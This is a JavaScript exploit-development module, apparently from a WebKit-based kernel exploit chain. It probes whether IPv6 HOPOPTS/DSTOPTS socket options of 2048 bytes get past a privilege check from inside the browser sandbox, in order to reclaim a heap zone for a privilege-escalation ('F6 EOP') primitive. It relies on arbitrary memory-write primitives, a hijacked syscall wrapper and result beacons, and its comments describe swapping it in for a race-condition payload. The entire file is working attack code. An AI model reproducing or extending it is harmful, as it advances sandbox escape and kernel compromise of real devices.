// IPv6 HOPOPTS/DSTOPTS priv-gate probe (non-destructive).
//
// Settles whether the WebKit sandbox can set a 2048-byte IPV6_HOPOPTS/DSTOPTS
// sticky option (→ a verbatim 4096-zone getter that would reclaim the F6 EOP).
// Both go through priv_check_cred(cred, 0x1f9); WebKit has no system cap so we
// expect EPERM — but if either returns 0, we have a persistent read getter and
// the F6 reclaim gets much simpler. RTHDR(2040) is a non-priv control that
// should succeed (but caps at the "2048" zone, one short of the EOP).
//
// Swap over payload.js. Restore the race with: cp dce_race.js payload.js.
// Reuses core.js globals AF_INET6/SOCK_DGRAM/SYSCALL — no redeclaration.

const IPPROTO_IPV6 = 41;
const OPT_HOPOPTS = 49;
const OPT_DSTOPTS = 50;
const OPT_RTHDR = 51;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let probed = false;

function poc_run() {
  // HOPOPTS/DSTOPTS header: [0]=next(0), [1]=hdr ext len; len=(ext+1)*8.
  // ext=0xff -> 2048 bytes (→ "4096" zone if the priv gate lets it through).
  const hbuf = malloc(2048);
  for (let i = 0; i < 2048; i += 8) write64(hbuf + i, 0);
  write8(hbuf + 1, 0xff);
  // RTHDR type-0: [1]=ext len (even), [2]=type 0, [3]=segleft=ext/2. ext=254 -> 2040.
  const rbuf = malloc(2040);
  for (let i = 0; i < 2040; i += 8) write64(rbuf + i, 0);
  write8(rbuf + 1, 254);
  write8(rbuf + 2, 0);
  write8(rbuf + 3, 127);

  const s = poc_syscall(SYSCALL.socket, [AF_INET6, SOCK_DGRAM, 0]);
  s.socket = true;
  const hop = poc_syscall(SYSCALL.setsockopt, [0, IPPROTO_IPV6, OPT_HOPOPTS, hbuf, 2048]);
  hop.fd = true;
  const dst = poc_syscall(SYSCALL.setsockopt, [0, IPPROTO_IPV6, OPT_DSTOPTS, hbuf, 2048]);
  dst.fd = true;
  const rth = poc_syscall(SYSCALL.setsockopt, [0, IPPROTO_IPV6, OPT_RTHDR, rbuf, 2040]);
  rth.fd = true;

  probed = true;
  // slots: 0 getpid, 1 socket, 2 hopopts, 3 dstopts, 4 rthdr
  return [s, hop, dst, rth];
}

function poc_main() {
  if (!probed) {
    beacon('HOPOPTS', 'probe missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1);
  const h = slot(2);
  const d = slot(3);
  const r = slot(4);
  const name = (x) => (x >= 0 ? 'OK(' + x + ')' : 'errno ' + -x);
  beacon('HOPOPTS', `socket=${fd} hopopts(2048)=${h} dstopts(2048)=${d} rthdr(2040)=${r}`);
  flush_beacons();
  const gateOpen = h === 0 || d === 0;
  beacon(
    'HOPOPTS',
    `hopopts=${name(h)} dstopts=${name(d)} rthdr=${name(r)} -> ${gateOpen ? 'PRIV GATE OPEN — persistent 4096-zone verbatim getter available!' : 'priv-gated (EPERM) as expected; ioctl-copyin reclaim stands'}`,
  );
  flush_beacons();
}
